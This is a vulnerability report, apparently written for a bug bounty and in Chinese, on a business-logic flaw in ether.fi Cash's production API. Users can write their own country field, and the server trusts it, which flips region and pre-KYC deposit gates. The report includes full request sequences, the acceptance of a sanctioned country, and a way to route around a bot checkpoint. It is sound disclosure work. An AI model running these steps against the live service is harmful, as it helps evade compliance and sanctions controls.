# ether.fi Cash 功能准入门槛自报绕过（业务逻辑 / 合规门槛）

## 结论
`country` 是客户端可写字段，服务端只校验"这个国家是否支持"（返回 isCountrySupported 布尔），
**不校验这个国家是不是用户真所在国**（无 IP 地理、无证件、无地址、无制裁名单校验）。
门槛本身不查真实状态，而是按「账号类型 + 自报国家」的后台配置派生。

已验证的两个消费点：
1. **onboarding 地区门槛** —— country 直接决定 `/onboarding/paths` 的 paths、`card.supported`、
   `journey` 的 residencyBlocked / bankingAvailable，从而决定能否进卡（rain）与银行（due）分支。
2. **pre-KYC「入金 $10」门槛** —— `/api/pre-kyc-requirements` 的 DEPOSIT 要求随自报国家翻转，
   零入金账号改成 BR 后即被判定"已满足"。

- 影响上限：low。卡发行仍被真实 KYC + 服务端 issuing 凭据挡住，未取得卡号/BIN/额度；
  pre-KYC 门槛只被前端消费，不是 Due/KYC 的服务端闸门。
- 通用判据：**"服务端把用户自报的属性当真，且该属性直接决定后续功能准入"**。

## 前置条件
1. 一个真实生产账号（自助注册即可，普通 retail 用户，userId/accountId 见响应）。
2. 有效 `session_<userId>` Cookie；请求头同时带
   - `X-Active-User: <userId>`
   - `X-Account-Id: <accountId>`
   - `X-Client-Platform: web`
3. 入口二选一：
   - **直连** `production.cash-api.aws.ether.fi`（python3 requests 即可，实测可跳过 www 的 Vercel Security Checkpoint）；
   - 若该主机也挂挑战：headed Chrome（playwright-core）过挑战后在页面上下文内同源 `fetch()` 发请求。
4. 账号未做 KYC（kycStatus=null），未提交任何证件/地址 —— 这样才能证明门槛是"自报"决定的。

## 复现序列（A：onboarding 地区门槛）

### 0) 基线：确认身份态与门槛
```
GET https://www.ether.fi/app/cash/api/onboarding/journey
Cookie: session_<userId>=<token>
X-Active-User: <userId>
X-Account-Id: <accountId>
X-Client-Platform: web

200 {"poll":true,"screen":"address","breadcrumb":"sumsub",
     "address":{"residencyBlocked":false,"bankingAvailable":true},
     "access":{"card":{"allowed":false,"reason":"legacy_kyc_approved"}}}
```
```
GET /app/cash/api/onboarding/paths?country=<当前未支持国>
→ paths 只有 due，card.supported=false，unsupportedReason="region_not_supported"
```

### 1) 写国 + 回读（这一步才是判据）
```
POST https://www.ether.fi/app/cash/api/v2/users/check-update-country/retail
Content-Type: application/json

{"country":"GB","region":null}

201 {"isCountrySupported":true,"isCountryRegionCashSupported":true}
```
```
GET /app/cash/api/v2/users/me
→ "country":"GB"
```

### 2) 阴性/阳性对照（证明缺的是来源校验，不是白名单校验）
| 写入 country | 响应 | users/me 回读 | journey / paths |
|---|---|---|---|
| US | 201 {"isCountrySupported":false,...} | country=US | paths=["due"]，card.supported=false，residencyBlocked=true |
| KP（制裁国） | 201 同上，**未被拒绝** | country=KP | — |
| GB | 201 {"isCountrySupported":true,...} | country=GB | paths=["rain","due"]，card.supported=true，residencyBlocked=false，bankingAvailable=true |

> 制裁国也被 201 接受并持久化，说明服务端完全没有来源/合规校验。

### 3) 进入被解锁的分支
```
POST /app/cash/api/onboarding/select
{"services":["card"],"entry":"card"}
201 {"kind":"rain","levelName":"rain-consumer-flow-v3"}

POST /app/cash/api/onboarding/select
{"services":["banking"],"entry":"banking"}
201 {"kind":"due","levelName":"Due-consumer-flow-v2"}
```
银行腿会对未 KYC 用户生成 Due 账号，并可读其内联 KYC 数据面：
```
GET /app/cash/api/due/<accountId>/account
200 {"service":"due","approved":false,"kycSubmissionStatus":"init","is_kyc_verified":false}

GET /app/cash/api/due/<accountId>/kyc-requirements
200 {...,"supportsInlineSubmission":true,
     "knownValues":{"address":{"country":"GB"}}}   # 随自报值同步
```

## 复现序列（B：pre-KYC「入金 $10」门槛 —— 同一根因的第二个消费点）

门槛数据源不是真实余额/入金流水，而是按「账号类型 + 自报国家」的后台配置派生。

### 基线（零余额、零流水 personal 账号）
```
GET https://production.cash-api.aws.ether.fi/api/pre-kyc-requirements
Cookie: session_<uid>=<tok>
X-Active-User: <uid>

200 {"satisfied":false,"requirements":[{"type":"DEPOSIT","satisfied":false,"value":10}]}
```

### 改国即翻真（未做任何入金）
```
POST /api/v2/users/check-update-country/retail
Content-Type: application/json

{"country":"BR"}
→ 201 {"isCountrySupported":true,"isCountryRegionCashSupported":true}

GET /api/pre-kyc-requirements
→ 200 {"satisfied":true,"requirements":[]}
```

### 可逆对照
```
POST {"country":"GB"} → 201
GET /api/pre-kyc-requirements
→ 200 {"satisfied":false,"requirements":[{"type":"DEPOSIT","satisfied":false,"value":10}]}
```
BR↔GB 两次往返稳定复现，排除缓存/单次偶发。全程
`balance.opSpendableUsdc="0"`、`transaction-history data:[]`、cashback 全 0 —— 未发生任何入金。

### 判据
- 判据 = 同一账号在**无任何入金**前提下，改 country 后 `GET /api/pre-kyc-requirements` 的 satisfied 翻转，且可逆。
- 只回 201 不算成立，必须回读 GET。

### 排除参数注入（阴性对照）
`satisfied` / `value` / `accountId` / `userId` / `requirements` / `force` 等 12 种 query、8 种头、
POST/PUT/PATCH 全部零差分（POST/PUT/PATCH 404，头交叉 1258）——翻转来自国家配置，不是参数注入。

## 上限证据（为什么只算 low）
```
POST /app/cash/api/onboarding/continue-card {}
400 {"code":"no_applicant_to_continue","message":"No existing verification to continue from."}

POST /app/cash/api/onboarding/kyc/consent   400 {"code":"programmatic_kyc_disabled"}
POST /app/cash/api/onboarding/kyc/submit    400 {"code":"programmatic_kyc_disabled"}

GET /app/cash/api/v2/cards/<accountId>      200 {"data":[]}          # 无卡对象
GET /app/cash/api/v1/issuing/cards          401 {"message":"Invalid credentials"}
spending-limits                             只读且与基线零差分
```
pre-KYC 门槛同样不构成服务端闸：satisfied=true 状态下
```
POST /api/due/<accountId>/account {"acceptedTerms":true}
400 {"message":"Your account is not KYC approved","error":"Bad Request","statusCode":400}
GET /kyc-link → 500 {"statusCode":500,"message":"Internal server error"}
kyc sdk-token / steps → 400 programmatic_kyc_disabled
```
该门槛只被前端消费（chunk 内 satisfied=false 时把「开始」按钮换成 Add funds 抽屉），
Due/KYC 服务端并不以它为闸，故 Due 通道未被打通。

## 跨账号边界（同为阴性，别再投）
- `POST /v2/users/check-update-country/retail` body 里带他人 accountId/userId → 只改自身 country（retail 用户级忽略 body accountId）。
- 把 `X-Active-User` 改成无对应 cookie 属主的 uid → 401 `SESSION_INVALID` (1258)。
- `GET /due/<他人 accountId>/account` → 403 Forbidden resource。

## 失败时的常见原因
- 直接 curl 打 www → 被 Vercel Security Checkpoint 拦，根本不是应用层响应。改打 `production.cash-api.aws.ether.fi` 或退回 headed 浏览器页面内同源 fetch。
- 只看 POST 的 201 就下结论 → 201 只表示"已记录"，必须回读（`GET /v2/users/me` 或 `GET /api/pre-kyc-requirements`）才算成立。
- 缺 `X-Active-User` 或与 cookie 属主不一致 → 401 SESSION_INVALID，看起来像漏洞不成立。
- 拿未 KYC 账号去要卡号/BIN 或打通 Due → 一定失败（programmatic_kyc_disabled / not KYC approved / data:[]），不要把 KYC 拦截误判为"国家绕过没生效"。